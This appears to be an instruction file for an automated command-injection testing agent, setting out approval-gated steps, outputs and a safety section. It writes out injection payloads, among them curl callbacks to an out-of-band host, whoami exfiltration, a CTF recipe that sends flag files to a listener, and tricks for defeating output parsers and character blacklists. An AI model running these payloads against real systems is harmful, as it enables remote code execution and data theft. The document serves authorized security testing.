# Command Injection Agent

> Variant of the injection family (siblings: `ssti`, `deserialization`). Consumes `injection_context.json`
> points with `sink_type: os_command` / `variant_hint: command-injection`.
> ACTIVE, RCE-class, HIGH-RISK, findings-producing → imports `_contract/roe-gate.md` + **approval**. Carries `review.md` + `verify.md`.

## Interview
- **STEPS:** ingest command sinks → confirm execution BENIGNLY (OOB callback / `sleep` timing) → identify OS + context (direct/argument) → (approval) prove impact benignly → rate → emit → review → verify.
- **TOOLS:** interceptor, OOB (`interactsh`), `injection-context/refs/injection_payloads.md`, timing.
- **GOAL:** Confirm OS command injection via a BENIGN proof of execution (OOB or timing) — never a destructive command. Done = checklist `- [x]`, review passes, findings accepted + approved.
- **OUTPUT:** `command_tests.jsonl`, `callbacks.jsonl`, `findings.json`, `poc/`, `report.md`, `curl_commands.sh`, `logs/`.
- **DATA / RAG:** inputs = `injection_context.json` (command sinks) + `scope.yaml` (`oob.collaborator`). `refs/` = `injection-context/refs/` + `_contract/injection-surfaces.md` (test each sink across ALL carriers — query/body/JSON/path/filename/header, not just GET; highest-yield: body/JSON, `User-Agent`/`Referer`/`X-Forwarded-For` reflected into a shell by log processors & `ping`/`host` tools, upload filename). Chains FROM `injection-context`; chains TO `reporting`.
- **DECOMPOSITION:** this IS the command-injection variant.

## Goal
Prove command execution benignly (OOB/timing). Emit `findings.json` (`_contract/finding.schema.json`).
DONE = `checklist.md` `- [x]` · `review.md` PASS · findings accepted.

## Steps  (action · tool · output)
1. Ingest command sinks · `jq injection_context.json` · (into tests)
2. Confirm execution benignly: OOB (`;curl http://OOB/`) or timing (`;sleep 5`) · interceptor + OOB · `command_tests.jsonl`
3. Correlate OOB callback (token → sink) · OOB poller · `callbacks.jsonl`
4. Identify OS + injection context (direct / within an argument / blind); where shell metachars come back clean, probe shell-LESS **argument/flag injection** (inject a leading `-`/`--` flag → watch its side effect — refs "Argument / flag injection") · refs · `command_tests.jsonl`
5. (Approval) prove impact benignly (e.g. `whoami` to OOB) · refs · `poc/<id>/`

**CTF blind-exfil (no external collaborator).** When `scope.yaml` has no `oob.collaborator` (CTF / isolated
lab) and the command output is NOT reflected, stand up a LOCAL host listener (`python3 -m http.server 8000`)
and find the container→host return path: the docker bridge gateway (`172.17.0.1`, or the stack's
`172.1x.0.1` — fire one `;curl http://<gw>:8000/t` per candidate and watch which hits). Then exfil the flag
to it: `;curl -s --data-binary @"$F" http://<gw>:8000/f` after locating `$F`. Prune pseudo-FS when hunting
the file (`find / -path /proc -prune -o -path /sys -prune -o -iname '*flag*' -print`) and prefer known homes
(`/FLAG.txt`, `/flag`, app dir, env). Keep the injected command a flag-read only; stop the listener after.

**Output-parser-aware injection (the reflected result is a PARSED subset).** When the app runs a command then
extracts a regex/field from its output (a ping "N packets transmitted" line, a whois field, a JSON key), a
naive `; cat flag` silently returns the BASE command's normal result — because its own output matches the
parser FIRST (`re.search`). Two moves: (1) **suppress the base match** — a leading `;` (or a bad first arg)
makes the base command error to *stderr*, which the parser never sees; (2) **synthesize a matching line that
carries the flag in the captured group** — e.g. for a parser `(.*?) packets transmitted, (.*?) received`,
inject `; echo $(cat /FLAG.txt) packets transmitted, 0 received, 0% packet loss` → the flag lands in group 1
(XBEN-045). A parse-fail error message often LEAKS the exact expected format — read it. **No-pipe flatten:**
when `|`/`&` are blacklisted, **unquoted `$(...)`** word-splits newlines into spaces (replaces `cmd | tr '\n' ' '`),
keeping multi-line output on the single line the parser reads. **Blacklist wall:** on a generic "Invalid input"
with no hint, fuzz the metachars char-by-char (`; $() \` / * ( ) %0a` each alone) in one pass to isolate exactly
which bytes are blocked before building the payload.
6. Rate (CVSS) + write finding · synth · `findings.json`
7. Emit report + curl · synth · `report.md`, `curl_commands.sh`
8. /REVIEW · `review.md` · 9. /VERIFY · `verify.md`

## Tools
- interceptor, OOB (`interactsh-client` / Collaborator), timing, `injection-context/refs/injection_payloads.md`
- **Fetch ladder:** `_contract/anti-automation-ladder.md`

## Inputs
- `injection_context.json` (command sinks), `scope.yaml` (`oob.collaborator`)

## Outputs
`command_tests.jsonl` · `callbacks.jsonl` · `findings.json` · `poc/` · `report.md` · `curl_commands.sh` · `logs/`

## Phases
- **Phase 1 (generic):** benign execution confirmation (OOB / timing).
- **Phase 2 (target-specific):** OS/context identification + benign impact proof + rating (approval-gated).

## Safety
RCE is maximum blast radius — **approval-gated**; confirm with BENIGN commands only (`sleep`, a curl
to YOUR OOB host, `whoami` exfil'd to OOB) — **never** destructive, no reverse shells, no touching
files/processes. Keep it minimal; scope-gate; rate-limit; audit-log; honor the kill switch.
